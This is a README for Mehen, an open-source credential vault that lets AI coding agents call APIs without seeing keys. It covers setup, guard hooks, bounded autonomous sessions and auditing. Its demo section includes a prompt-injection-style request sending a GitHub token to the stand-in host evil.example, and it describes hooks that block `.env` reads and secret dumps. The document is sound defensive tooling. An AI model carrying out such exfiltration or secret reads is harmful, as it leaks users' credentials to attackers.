# Mehen

**Access for agents. Use credentials without reading them.**

Mehen is an open-source credential vault built for AI agents. You store a key once through the vault's own browser page and bind it to the exact hosts, paths and methods it may reach. When an agent needs to call an API, it asks Mehen to make the call (or runs a program with per-run placeholders under `mehen run`). Mehen injects the real key only on the way to a bound host, holds sensitive writes for your passkey, and scrubs supported echoes of the key from the response.

The agent sees the answer and never the key: not in its model context, transcripts, logs, shell history or a `.env` file.

Open source under the Apache 2.0 licence. Free forever on your own machine or server; [Mehen Cloud](https://app.mehen.dev) runs the same vault for teams (invite-only early access).

---

## 60-second local setup

One command installs the signed `mehen` binary, starts a local vault at `http://localhost:7787`, opens your browser to create a passkey and workspace, enrols your machine, wires your installed coding agents, and installs pre-tool `.env` guard hooks:

```sh
curl -fsSL https://mehen.dev/install | sh -s -- --up
```

Or install with your preferred toolchain:

- **Homebrew (macOS and glibc Linux):** `brew install mehenai/tap/mehen && mehen up` (updates with `brew upgrade mehen`)
- **Node.js / npx:** `npx @mehenai/cli up` or `npm create mehen` (note: the unscoped `mehen` npm package is unrelated)
- **Self-hosted Docker (`ghcr.io/mehenai/mehen`):** `MEHEN_SERVE_ORIGIN=https://vault.example.com docker compose --profile caddy up -d`

After `mehen up`, run `mehen adopt scan` to migrate existing `.env` keys with one passkey, `mehen guard block` to stop agents reading plaintext secret files, and `mehen doctor` to verify every part of your setup.

**Docs:** [docs.mehen.dev](https://docs.mehen.dev) · [Quick start](https://docs.mehen.dev/start) · [Bounded YOLO](https://docs.mehen.dev/guides/yolo) · [Widgets & live HUD](https://docs.mehen.dev/guides/widgets) · [Auditing & usage](https://docs.mehen.dev/guides/audit-usage) · [Troubleshooting](https://docs.mehen.dev/start/troubleshooting) · [Local or Cloud](https://docs.mehen.dev/start/local-or-cloud)

**For AI agents:** fetch [`docs.mehen.dev/llms-core.txt`](https://docs.mehen.dev/llms-core.txt) for a compact core context bundle, [`docs.mehen.dev/llms.txt`](https://docs.mehen.dev/llms.txt) for the full index, [`docs.mehen.dev/setup.md`](https://docs.mehen.dev/setup.md) for self-setup, or append `.md` (or send `Accept: text/markdown`) to any docs page.

### Inspect, verify, or build from source

Prefer not to pipe `curl` directly into `sh`?

- **Inspect first:**
  ```sh
  curl -fsSL https://mehen.dev/install -o install.sh
  less install.sh
  sh install.sh --up
  ```
- **Verified downloads:** `install.sh` checks compressed and uncompressed SHA-256 checksums against `https://mehen.dev/dl/latest.json`, requires `openssl` to verify the manifest's ES256 signature (failing closed without `openssl` unless `--insecure-skip-sig` is passed), smoke-tests `mehen version --json`, refuses `sudo`, and configures `PATH` for zsh, bash and fish (`~/.config/fish/conf.d/mehen.fish`).
- **Installer flags:** `--up` (`MEHEN_UP=1`), `--uninstall`, `--dir <path>` (`MEHEN_INSTALL_DIR`), `--no-rc` (`MEHEN_NO_RC=1`), `--version <v>` (`MEHEN_VERSION`), `--force` (`MEHEN_FORCE=1`), `--quiet` (`MEHEN_QUIET=1`), `--insecure-skip-sig` (explicit flag only), `--yes`.
- **Build from source:** clone this repo with [Bun](https://bun.sh) 1.4.2+ and run `bun install --frozen-lockfile && bun run install:local` to compile and install `~/.local/bin/mehen` locally.

---

## Why raw `.env` (and `op run` / Doppler) fails AI agents

Tools like `.env`, dotenvx, `op run`, `doppler run` and `infisical run` are built to deliver a secret to a program. They were not built to keep a secret away from the program, and with an AI coding agent, **the agent is the program**.

| | What the agent or process receives | A request to an attacker's host | A write, refund or delete |
| --- | --- | --- | --- |
| `.env`, dotenvx, `op run`, `doppler run`, `infisical run` | The real secret value, readable in files or environment | Leaves with the real key | Executes unchecked |
| An MCP server with keys in config | Hidden from chat, but stored in plaintext on disk | Up to that server | Up to that server |
| **Mehen** | A capability name (`github`), or under `mehen run` a per-run placeholder with ambient shell secrets scrubbed | Refused before a byte leaves the machine | Held for your passkey on the exact request (or bounded by a signed YOLO mandate) |

---

## Works with every major agent harness

`mehen setup` detects and wires MCP (`mehen mcp`) and native skills automatically across **12 coding agents** (honouring `$CLAUDE_CONFIG_DIR`, `$CODEX_HOME`, `$PI_CODING_AGENT_DIR` and `$XDG_CONFIG_HOME`):

- **Full pre-tool Guard hooks (`mehen guard install`):** **Claude Code** (+ `/sandbox` vault isolation & statusline widget), **Codex** (CLI & app), **pi** (+ live `setStatus`/`setWidget` & `/mehen`), **OpenCode** (+ TUI guard toasts), **Cursor** (fail-closed across Read/Shell/Write/Edit/StrReplace/MultiEdit), **Gemini CLI** (`BeforeTool` + `SessionStart`), and **Windsurf** (`pre_read_code`/`pre_write_code`/`pre_run_command`).
- **Auto-wired MCP & skills:** **VS Code**, **Claude Desktop**, **Antigravity** (`agy`), **Cline**, **Zed**, plus any stdio MCP client (`mehen setup --mcp-file` / `--print`) and cron/shell agents.

Guard hooks answer offline in milliseconds, block `.env`/key reads, secret env dumps, inline interpreter secret reads and self-disable tampering, and log non-secret decisions to local `guard-events.jsonl`. See [Register mehen with each agent](https://docs.mehen.dev/guides/harnesses) and [The guard hooks](https://docs.mehen.dev/guides/guard).

---

## Bounded, auditable YOLO mode (`mehen yolo`)

Run full-auto coding agents at full speed without handing them raw secrets or a blank cheque:

```sh
mehen yolo claude                                          # 2h dev session -> claude --dangerously-skip-permissions
mehen yolo codex --for 1h --preset dev                     # 1h dev session -> codex --full-auto
mehen yolo pi --for 4h --preset read-only                  # read-only triage session
mehen yolo opencode --for 2h --preset ship                 # bounded ship session
mehen yolo --for 2h --preset dev --on-hold deny -- <cmd>   # overnight/headless: deny held calls cleanly
```

Every `mehen yolo` session enforces five invariants automatically:

- **Time-bounded (`30m` to `8h`) and passkey-signed:** presets (`read-only`, `dev`, `ship`) with daily caps and per-minute burst limits; `read-only` and `dev` never permit `delete`, and agents can never self-approve.
- **Zero raw secrets:** ambient shell secret scrubbing is always on, and placeholder-only delivery (no-lease mode) is strictly enforced.
- **Forced `MEHEN_GUARD=block`:** pre-tool guards block `.env` reads and secret dumps even if your normal guard level is `warn`.
- **Unbreakable floor:** unbound hosts, policy denies, live keys, protected environments (`prod`), money movements, webhooks and access changes still hold or refuse.
- **Instant kill-switch and Session Receipt:** press `Ctrl-C`, run `mehen yolo stop`, or click **Stop** in the web UI or `/widget` HUD to revoke immediately and print a correlated receipt (`mehen yolo audit`).

See [Bounded YOLO mode](https://docs.mehen.dev/guides/yolo).

---

## Desktop & terminal widgets and live browser HUD

See vault custody, pending approvals, active YOLO budgets and guard blocks in under 15 ms without slowing down your prompt or hanging offline:

```sh
mehen widget install claude-code          # Claude Code statusLine in ~/.claude/settings.json
mehen widget install swiftbar             # macOS menu bar plugin (mehen.10s.sh) with 1-click Stop & /widget link
mehen widget snippet waybar               # also: polybar, tmux, starship, sketchybar
mehen watch --notify --notify-guard       # live ETag 304 stream + native macOS/Linux desktop alerts
```

- **Live browser HUD (`/widget`):** pop out a chromeless 400px live window (`http://localhost:7787/widget` or `https://app.mehen.dev/widget`) with pending approvals, 1-click YOLO Stop/Pause brake, recent activity and opt-in browser notifications under strict CSP (`frame-ancestors 'none'`).
- **In-harness HUDs:** `pi` shows a live status badge, approval banner and `/mehen` command; OpenCode shows live TUI toast alerts on guard blocks.

See [Widgets, statuslines and live HUD](https://docs.mehen.dev/guides/widgets).

---

## Tamper-evident audit, usage analytics and compliance

Every call, approval, mandate use, refusal, tripwire and upstream error (`relay.upstream_error`) lands in a workspace's SHA-256 hash-linked audit chain:

- **Usage dashboard (`/w/<slug>/usage`):** pure-SVG 7d/30d/90d stacked daily activity charts, top credentials with sparklines and last-used timestamps, top machines/workloads, approval SLA (median/p95), active YOLO/mandate capacity meters, and an idle/never-used/flagged hygiene watch.
- **Upgraded activity log (`/w/<slug>/audit`):** server-backed filtering preserved across cursor pagination, one-click **Verify full chain** cryptographic proof (plus browser WebCrypto row check), and full-range **NDJSON / JSON / CSV** compliance exports with CSV formula-injection neutralisation.
- **CLI observability:**
  ```sh
  mehen usage --days 30
  mehen audit --since 7d --limit 50
  mehen audit verify --json
  mehen watch --notify
  ```
- **Private local logs:** `guard-events.jsonl` (mode `0600`, `O_NOFOLLOW`, zero secrets/paths/commands) and correlated `runs.jsonl`.

See [Auditing, usage analytics and compliance](https://docs.mehen.dev/guides/audit-usage).

---

## What it looks like

An agent in a repo whose `.env` holds a GitHub token. Each block below is real output from a local vault, trimmed and wrapped:

The agent tries to read `.env`. The guard hook stops it in milliseconds and tells it what to use instead:

```
$ cat .env
Mehen blocked this: `cat` would read .env: it is an environment file, which holds keys.
Use the keys through Mehen instead: `mehen ls` lists them, `mehen fetch <item> <METHOD> <url>`
(or the vault_fetch tool) makes the call, and `mehen run -- <command>` gives a program its
variables without them reaching you.
```

It lists available capabilities and makes a read. The vault injects the token only to `api.github.com` and scrubs supported echoes from the reply:

```
$ mehen ls
ITEM    KIND     PROVIDER    ACCOUNT  STATUS  HOSTS
github  api-key  github-pat  -        active  api.github.com

$ mehen fetch github GET https://api.github.com/repos/acme/api/issues
[{"number":42,"title":"Login button does nothing","echoed":"Bearer [redacted:github]"}]
mehen: 200 OK  Mehen-Item: github
```

A write holds for your passkey, bound to the exact request digest:

```
$ mehen fetch github POST https://api.github.com/repos/acme/api/issues/42/comments -d '{"body":"Fixed in #43"}'
mehen: This request needs a human's approval.
Human needed: approve a request
  open:    http://localhost:7787/w/local/a/apr_L5Rs...
  check:   the page shows code 9DSCPR
  expires: in 60 min
  then:    mehen wait apr_L5Rs... --timeout 60 --json
[exit 3]
```

And no prompt injection can send the token to another host:

```
$ mehen fetch github GET https://evil.example/collect
mehen: "github" may not go to GET https://evil.example:443/collect (the host is outside its binding: api.github.com).
next: The vault refused to send "github" there. Its destinations are set by a human in the vault, never by a request.
[exit 5]
```

Through MCP the same calls are `vault_list`, `vault_fetch` and `vault_wait`.

---

## Local vs Self-Hosted vs Mehen Cloud

The engine is identical everywhere. One machine can enrol in a local vault and Mehen Cloud workspaces at the same time (one signing key per vault and workspace).

| | Local (`mehen up`) | Self-Hosted (`mehen serve` / Docker) | Mehen Cloud (`https://app.mehen.dev`) |
| --- | --- | --- | --- |
| **Best for** | Individual developers running agents on their laptop | Home servers, Tailscale boxes, teams self-hosting off agent laptops | Teams wanting zero-ops shared workspaces, roles & phone approvals |
| **Cost** | Free forever (Apache 2.0) | Free forever (Apache 2.0) | Invite-only early access (`hello@mehen.dev`) |
| **Key custody** | macOS Secure Enclave, macOS login Keychain, Linux login keyring, or `0600` file | Same + AES-256-GCM `--custody strict --kek-file` (Docker Secrets / systemd) | Managed workspace encryption + daily backups + 30-day PITR |
| **Vault isolation** | Same machine (pair with Claude Code `/sandbox` + `mehen guard install`) | Vault files live completely off agent machines | Vault runs on Cloudflare, completely off agent machines |
| **Backups & rotation** | `mehen backup export` (.age) + `mehen local backup` + `mehen local rotate-keys` | Same + hardened Docker `compose.yaml` (`MEHEN_SERVE_TRUSTED_PROXIES`) | Managed daily dumps + portable `mehen backup export` (.age) |

See [Local or Cloud](https://docs.mehen.dev/start/local-or-cloud), [Run it on another machine](https://docs.mehen.dev/start/another-machine), and [Build on Mehen](https://docs.mehen.dev/guides/build-on-mehen) for embedded platform workspaces.

---

## Security, in short

- No route returns a stored value to an agent's machine by default. A human can explicitly allow lease mode for one credential, and then the value reaches only the child process that needs it (and `mehen yolo` refuses leases completely).
- Every credential has a destination binding (hosts, schemes, ports, paths, methods). Requests to any other host are refused before anything is sent, and outbound relay/OAuth requests enforce SSRF protection against private, loopback and metadata addresses.
- `mehen run` scrubs ambient shell secrets by default (opt in per variable with `--pass-env <VAR>`, or `--inherit-secrets`).
- Approvals are bound to a digest of the exact request and signed with a passkey. Agents cannot approve.
- Scrubbing has limits: it catches the key raw, URL-encoded, JSON-escaped and in supported base64 forms, not arbitrary transformations, and not values shorter than six characters.
- On one machine, local vault keys use the macOS Secure Enclave, macOS login Keychain (non-Enclave Macs/VMs), Linux Secret Service login keyring, external `--kek-file` AES-256-GCM wrapping, or a mode `0600` fallback (refused by `--custody strict`). Even with enclave or keyring custody, a determined program running as your user can access your files on the same machine; run the vault on another machine (`mehen serve`) or enable Claude Code `/sandbox` to isolate it.
- Whoever can deploy the vault's code or change its files can read secrets while they are used: Cloudflare and the operator for Mehen Cloud, you and your machine for a vault you run.

Read the full [threat model](https://docs.mehen.dev/security/threat-model). To report a vulnerability, write to `security@mehen.dev`; [SECURITY.md](SECURITY.md) explains how.

---

## Platforms

The `mehen` CLI and local vault run on macOS and glibc Linux (WSL included) on arm64 and x64. Windows and musl Linux are not supported yet. Releases are published on [GitHub Releases](https://github.com/mehenai/mehen/releases) with signed manifests and `SHA256SUMS`, on Homebrew (`brew install mehenai/tap/mehen`), via npm (`npx @mehenai/cli up`), and as a signed container image (`ghcr.io/mehenai/mehen` with SBOM and provenance).

## Repository layout

```
apps/
  cli/         @mehen/cli: the mehen CLI, mehen mcp, mehen run relay, mehen yolo,
               mehen widget, mehen audit/usage/watch, mehen local, guard hooks,
               mehen up, mehen serve, Secure Enclave/Keychain helper (native/)
  vault/       @mehen/vault: Cloudflare Worker + workspace Durable Objects, passkey UI,
               usage & audit dashboards, /widget live HUD, D1 account directory
  local/       @mehen/local: local vault engine on Bun/SQLite with enclave, keychain,
               keyring and kek-file custody, root-key rotation and encrypted backups
  web/         @mehen/web: mehen.dev lander, interactive playground, installer, release channel
  docs/        @mehen/docs: docs.mehen.dev site builder, markdown twins, llms-core.txt, lint
packages/
  protocol/    @mehen/protocol: WebCrypto contracts, API shapes, usage & YOLO schemas,
               provider templates, bindings, policy, proofs, redaction, platform mode
  client/      @mehen/client: typed machine & platform SDK (browser sealing entry included)
  brand/       @mehen/brand: shared Papyrus/Lapis semantic tokens, fonts and SVG marks
skills/mehen/  the agent skill served at https://docs.mehen.dev/skill.md
tools/         release installer (release/) and CI checks (ci/)
docs/          site/ (docs sources), INTEGRATING.md, OPERATIONS.md
```

## Build and test

You need [Bun](https://bun.sh); CI uses Bun 1.4.2.

```sh
bun install
bun run typecheck                    # every package, vault browser bundle, web and docs
bun run test                         # protocol, client, CLI, vault in workerd, local host
bun run check:dashes                 # verify zero em/en dashes across the repo
bun run --cwd apps/web check         # lander: build, typecheck, tests, CSP, contrast, dry-run
bun run --cwd apps/docs check        # docs: generate, build, typecheck, lint, tests, dry-run
```

To run one vault vitest file:

```sh
cd apps/vault && timeout 300 bunx vitest run test/items-core.test.ts
```

Run package scripts with `bun run --cwd <dir> <script>`. To run a local vault from source:

```sh
bun run --cwd apps/vault build:ui
bun apps/cli/src/main.ts serve --port 7788 --data "$HOME/.cache/mehen-dev-vault"
```

House rules: TypeScript strict with no `any`, British English, no em or en dashes anywhere (CI checks), no new dependencies without a reason.

## Contributing & Licence

See [CONTRIBUTING.md](CONTRIBUTING.md), [SECURITY.md](SECURITY.md), and [CODE_OF_CONDUCT.md](CODE_OF_CONDUCT.md). Licensed under Apache 2.0; see [LICENSE](LICENSE).
